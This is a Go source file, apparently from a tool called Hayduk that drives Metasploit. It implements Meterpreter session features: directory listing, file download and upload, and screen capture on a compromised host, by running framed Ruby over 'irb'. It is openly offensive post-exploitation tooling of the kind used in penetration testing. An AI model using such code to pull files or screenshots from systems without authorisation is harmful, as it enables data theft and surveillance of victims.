package engine

import (
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"strconv"
	"strings"
	"time"

	"github.com/jolovicdev/go-msf/v2"
	"github.com/jolovicdev/hayduk/internal/protocol"
)

// Browser file transfers and inline screenshots stream bytes directly over the
// Meterpreter session channel (`client.fs.file` / `client.ui.screenshot`) via
// Meterpreter's `irb -e` dispatcher. That avoids writing target artifacts to
// the msfrpcd host's disk and works identically against local, containerized,
// SSH-tunneled, and remote msfrpcd daemons with no shared filesystem.

// maxTransferBytes caps one browser transfer so a huge remote file cannot
// exhaust memory in msfrpcd or Hayduk.
const maxTransferBytes = 64 << 20

const downloadChunkBytes = 64 * 1024

// uploadChunkBytes bounds raw bytes sent per Meterpreter RPC write call
// (192 KiB raw = 256 KiB base64). Var so tests can exercise multi-chunk
// uploads with small fixtures.
var uploadChunkBytes = 192 * 1024

// beginTool prepares one meterpreter tool call: toolsMu held and the monitor
// unwatched so the tool read and the live stream never race as two readers on
// one channel. The returned func restores both on every path.
func (e *Engine) beginTool(sid string) (*gomsf.MeterpreterSession, func(), *protocol.ErrorBody) {
	e.toolsMu.Lock()
	e.mu.Lock()
	rpc := e.rpc
	session := e.sessions[sid]
	_, attached := e.interactBufs[sid]
	mon := e.monitor
	e.mu.Unlock()
	if rpc == nil {
		e.toolsMu.Unlock()
		return nil, nil, notConnected()
	}
	if session == nil {
		e.toolsMu.Unlock()
		return nil, nil, &protocol.ErrorBody{Code: protocol.CodeSessionNotFound, Message: "no session " + sid}
	}
	if session.Type != "meterpreter" {
		e.toolsMu.Unlock()
		return nil, nil, badParam("session tools need a meterpreter session; use Interact for shells")
	}
	if attached && mon != nil {
		mon.UnwatchSession(sid)
	}
	done := func() {
		if attached && mon != nil {
			e.mu.Lock()
			_, stillAttached := e.interactBufs[sid]
			sameMon := e.monitor == mon
			e.mu.Unlock()
			if stillAttached && sameMon {
				mon.WatchSession(sid)
			}
		}
		e.toolsMu.Unlock()
	}
	return gomsf.NewMeterpreterSession(rpc, sid), done, nil
}

func randomName() string {
	var b [8]byte
	if _, err := rand.Read(b[:]); err != nil {
		return strconv.FormatInt(time.Now().UnixNano(), 16)
	}
	return hex.EncodeToString(b[:])
}

func (e *Engine) sessionFsList(ctx context.Context, p protocol.SessionFsListParams) (json.RawMessage, *protocol.ErrorBody) {
	ms, done, eb := e.beginTool(p.SID)
	if eb != nil {
		return nil, eb
	}
	defer done()
	rctx, cancel := context.WithTimeout(ctx, 60*time.Second)
	defer cancel()

	path := strings.TrimSpace(p.Path)
	if path == "" {
		out, err := ms.RunSingle(rctx, "pwd")
		if err != nil {
			return nil, mapErr(err)
		}
		path = strings.TrimSpace(cleanOutput(out))
	}
	out, err := ms.RunSingle(rctx, "ls "+consoleArg(path))
	if err != nil {
		return nil, mapErr(err)
	}
	listing := cleanOutput(out)
	entries, listedPath, perr := parseFsListing(listing)
	if perr != "" {
		return nil, badParam(perr)
	}
	if listedPath != "" {
		path = listedPath
	}
	sep, err := ms.DirectorySeparator(rctx)
	if err != nil || sep == "" {
		sep = "/"
		if strings.Contains(path, "\\") {
			sep = "\\"
		}
	}
	return mustJSON(protocol.FsListPayload{Path: path, Separator: sep, Entries: entries}), nil
}

// parseFsListing pulls structured rows out of meterpreter's ls table:
// Mode Size Type Last-modified Name, where Type is "dir" or "fil" and the
// modified column spans date, time and zone. The "Listing:" header carries
// the path the session resolved. "." and ".." never appear: ls omits them.
func parseFsListing(out string) (entries []protocol.FsEntry, listedPath, errText string) {
	var errLines []string
	inTable := false
	for _, raw := range strings.Split(out, "\n") {
		line := strings.TrimSpace(raw)
		if line == "" {
			continue
		}
		if rest, ok := strings.CutPrefix(line, "Listing:"); ok {
			listedPath = strings.TrimSpace(rest)
			continue
		}
		if strings.HasPrefix(line, "[-]") {
			errLines = append(errLines, line)
			continue
		}
		if strings.HasPrefix(line, "No entries exist") {
			return nil, listedPath, ""
		}
		fields := strings.Fields(line)
		if fields[0] == "Mode" {
			inTable = true
			continue
		}
		if !inTable || len(fields) < 4 || strings.HasPrefix(fields[0], "-") {
			continue
		}
		kind := ""
		switch fields[2] {
		case "dir":
			kind = "dir"
		case "fil":
			kind = "file"
		default:
			continue
		}
		size, _ := strconv.ParseInt(fields[1], 10, 64)
		var name, modified string
		if dateIdx := findDateField(fields); dateIdx >= 0 && dateIdx+3 <= len(fields) {
			modified = strings.Join(fields[dateIdx:dateIdx+3], " ")
			name = strings.Join(fields[dateIdx+3:], " ")
		} else {
			name = strings.Join(fields[3:], " ")
		}
		if name == "" {
			continue
		}
		entries = append(entries, protocol.FsEntry{Name: name, Size: size, Kind: kind, Modified: modified})
	}
	if len(entries) == 0 && len(errLines) > 0 {
		return nil, listedPath, strings.Join(errLines, " ")
	}
	if !inTable && len(entries) == 0 && listedPath == "" && len(errLines) == 0 && strings.TrimSpace(out) != "" {
		return nil, "", "could not read a directory listing from: " + firstLine(out)
	}
	return entries, listedPath, ""
}

func findDateField(fields []string) int {
	for i, f := range fields {
		if len(f) == 10 && f[4] == '-' && f[7] == '-' {
			if _, err := time.Parse("2006-01-02", f); err == nil {
				return i
			}
		}
	}
	return -1
}

func firstLine(s string) string {
	line, _, _ := strings.Cut(strings.TrimSpace(s), "\n")
	if len(line) > 160 {
		line = line[:160] + "…"
	}
	return line
}

func hasErrorLine(s string) bool {
	for _, raw := range strings.Split(s, "\n") {
		if strings.HasPrefix(strings.TrimSpace(raw), "[-]") {
			return true
		}
	}
	return false
}

// errorLine returns the first Metasploit [-] error line in s, falling back to
// firstLine so callers surface the actual failure instead of a banner or echo.
func errorLine(s string) string {
	for _, raw := range strings.Split(s, "\n") {
		line := strings.TrimSpace(raw)
		if strings.HasPrefix(line, "[-]") {
			return firstLine(line)
		}
	}
	return firstLine(s)
}

// remoteBaseName trims the last segment of a path that may use either
// separator: the remote OS decides, not the host running Hayduk.
func remoteBaseName(path string) string {
	if i := strings.LastIndexAny(path, "/\\"); i >= 0 {
		return path[i+1:]
	}
	return path
}

// transferFrame holds per-call random markers that frame structured bytes
// inside Meterpreter's console output stream so unrelated status lines or
// prompts can never corrupt the payload.
type transferFrame struct {
	dataPrefix string
	errPrefix  string
	endMarker  string
}

func newTransferFrame() transferFrame {
	tag := randomName()
	return transferFrame{
		dataPrefix: "HDK_D_" + tag + ":",
		errPrefix:  "HDK_E_" + tag + ":",
		endMarker:  "HDK_Z_" + tag,
	}
}

// runFramedIRB runs a single-line Ruby expression (no single quotes or line
// breaks) inside Meterpreter's `irb -e` dispatcher and decodes the framed
// base64 payload or error.
func runFramedIRB(ctx context.Context, ms *gomsf.MeterpreterSession, frame transferFrame, expr string, timeout time.Duration) ([]byte, *protocol.ErrorBody) {
	cmd := "irb -e '" + expr + "'"
	out, err := ms.RunWithOutput(ctx, cmd, []string{
		frame.endMarker,
		"Unknown command: irb",
		"[-] Error while running command irb",
	}, timeout)
	if err != nil {
		return nil, mapErr(err)
	}
	return parseFramedTransfer(cleanOutput(out), frame)
}

func parseFramedTransfer(listing string, frame transferFrame) ([]byte, *protocol.ErrorBody) {
	var (
		data    []byte
		errText string
		sawEnd  bool
	)
	for _, raw := range strings.Split(listing, "\n") {
		if _, after, ok := strings.Cut(raw, frame.errPrefix); ok {
			b64 := strings.TrimSpace(after)
			if decoded, err := base64.StdEncoding.DecodeString(b64); err == nil {
				errText = strings.TrimSpace(string(decoded))
			} else {
				errText = b64
			}
			continue
		}
		if _, after, ok := strings.Cut(raw, frame.dataPrefix); ok {
			chunk, err := base64.StdEncoding.DecodeString(strings.TrimSpace(after))
			if err != nil {
				return nil, &protocol.ErrorBody{Code: protocol.CodeInternal, Message: "corrupt transfer chunk from meterpreter"}
			}
			if len(data)+len(chunk) > maxTransferBytes {
				return nil, badParam(fmt.Sprintf("file exceeds browser transfer cap (%d bytes)", maxTransferBytes))
			}
			data = append(data, chunk...)
			continue
		}
		if strings.Contains(raw, frame.endMarker) {
			sawEnd = true
		}
	}
	if errText != "" {
		return nil, badParam(errText)
	}
	if !sawEnd {
		if strings.Contains(listing, "Unknown command: irb") {
			return nil, &protocol.ErrorBody{Code: protocol.CodeInternal, Message: "meterpreter session does not support irb channel transfer"}
		}
		if hasErrorLine(listing) {
			return nil, &protocol.ErrorBody{Code: protocol.CodeInternal, Message: errorLine(listing)}
		}
		return nil, &protocol.ErrorBody{Code: protocol.CodeInternal, Message: "incomplete transfer response from meterpreter"}
	}
	return data, nil
}

func (e *Engine) sessionFileDownload(ctx context.Context, p protocol.SessionFileRefParams) (json.RawMessage, *protocol.ErrorBody) {
	if strings.TrimSpace(p.Path) == "" {
		return nil, badParam("path is required")
	}
	ms, done, eb := e.beginTool(p.SID)
	if eb != nil {
		return nil, eb
	}
	defer done()

	frame := newTransferFrame()
	pathB64 := base64.StdEncoding.EncodeToString([]byte(p.Path))
	// All user input enters Ruby as strict base64, so no quotes, backslashes,
	// or shell metacharacters ever touch Ruby source or Shellwords parsing.
	expr := fmt.Sprintf(
		`require "base64"; begin; p = Base64.strict_decode64("%s").force_encoding("UTF-8"); f = client.fs.file.new(p, "rb"); n = 0; begin; while (c = f.read(%d)); break if c.empty?; n += c.bytesize; raise "file exceeds browser transfer cap (%d bytes)" if n > %d; print_line("%s" + Base64.strict_encode64(c)); end; rescue EOFError; ensure; f.close if f; end; print_line("%s"); rescue ::Exception => e; print_line("%s" + Base64.strict_encode64(e.message.to_s)); print_line("%s"); end`,
		pathB64, downloadChunkBytes, maxTransferBytes, maxTransferBytes,
		frame.dataPrefix, frame.endMarker, frame.errPrefix, frame.endMarker,
	)
	data, eb := runFramedIRB(ctx, ms, frame, expr, 120*time.Second)
	if eb != nil {
		return nil, eb
	}
	return mustJSON(protocol.FileTransferPayload{
		Filename:   remoteBaseName(p.Path),
		DataBase64: base64.StdEncoding.EncodeToString(data),
		Size:       len(data),
	}), nil
}

func (e *Engine) sessionFileUpload(ctx context.Context, p protocol.SessionFileUploadParams) (json.RawMessage, *protocol.ErrorBody) {
	if strings.TrimSpace(p.Path) == "" {
		return nil, badParam("path is required")
	}
	data, err := base64.StdEncoding.DecodeString(p.DataBase64)
	if err != nil {
		return nil, badParam("dataBase64 is not valid base64")
	}
	if len(data) == 0 {
		return nil, badParam("nothing to upload")
	}
	if len(data) > maxTransferBytes {
		return nil, badParam(fmt.Sprintf("upload is %d bytes; browser transfers are capped at %d", len(data), maxTransferBytes))
	}

	ms, done, eb := e.beginTool(p.SID)
	if eb != nil {
		return nil, eb
	}
	defer done()

	pathB64 := base64.StdEncoding.EncodeToString([]byte(p.Path))
	chunkSize := uploadChunkBytes
	if chunkSize <= 0 {
		chunkSize = 192 * 1024
	}
	for offset := 0; offset < len(data); offset += chunkSize {
		end := min(offset+chunkSize, len(data))
		mode := "ab"
		if offset == 0 {
			mode = "wb"
		}
		frame := newTransferFrame()
		chunkB64 := base64.StdEncoding.EncodeToString(data[offset:end])
		expr := fmt.Sprintf(
			`require "base64"; begin; p = Base64.strict_decode64("%s").force_encoding("UTF-8"); d = Base64.strict_decode64("%s"); f = client.fs.file.new(p, "%s"); begin; i = 0; while i < d.bytesize; w = f.write(d.byteslice(i, d.bytesize - i)); raise "short write to remote file" if w.nil? || w <= 0; i += w; end; ensure; f.close if f; end; print_line("%s"); rescue ::Exception => e; print_line("%s" + Base64.strict_encode64(e.message.to_s)); print_line("%s"); end`,
			pathB64, chunkB64, mode, frame.endMarker, frame.errPrefix, frame.endMarker,
		)
		if _, eb := runFramedIRB(ctx, ms, frame, expr, 120*time.Second); eb != nil {
			return nil, eb
		}
	}
	return mustJSON(protocol.SessionRunPayload{
		Output: fmt.Sprintf("[*] Uploaded %d bytes -> %s", len(data), p.Path),
	}), nil
}

func (e *Engine) sessionScreenshot(ctx context.Context, p protocol.SessionFileRefParams) (json.RawMessage, *protocol.ErrorBody) {
	ms, done, eb := e.beginTool(p.SID)
	if eb != nil {
		return nil, eb
	}
	defer done()

	frame := newTransferFrame()
	expr := fmt.Sprintf(
		`require "base64"; begin; d = client.ui.screenshot(50); raise "No screenshot data was returned." if d.nil? || d.empty?; raise "screenshot exceeds browser transfer cap (%d bytes)" if d.bytesize > %d; print_line("%s" + Base64.strict_encode64(d)); print_line("%s"); rescue ::Exception => e; print_line("%s" + Base64.strict_encode64(e.message.to_s)); print_line("%s"); end`,
		maxTransferBytes, maxTransferBytes, frame.dataPrefix, frame.endMarker, frame.errPrefix, frame.endMarker,
	)
	data, eb := runFramedIRB(ctx, ms, frame, expr, 60*time.Second)
	if eb != nil {
		return nil, eb
	}
	if len(data) == 0 {
		return nil, badParam("No screenshot data was returned.")
	}
	return mustJSON(protocol.FileTransferPayload{
		Filename:   fmt.Sprintf("screenshot-%s.jpeg", randomName()[:8]),
		DataBase64: base64.StdEncoding.EncodeToString(data),
		Size:       len(data),
	}), nil
}
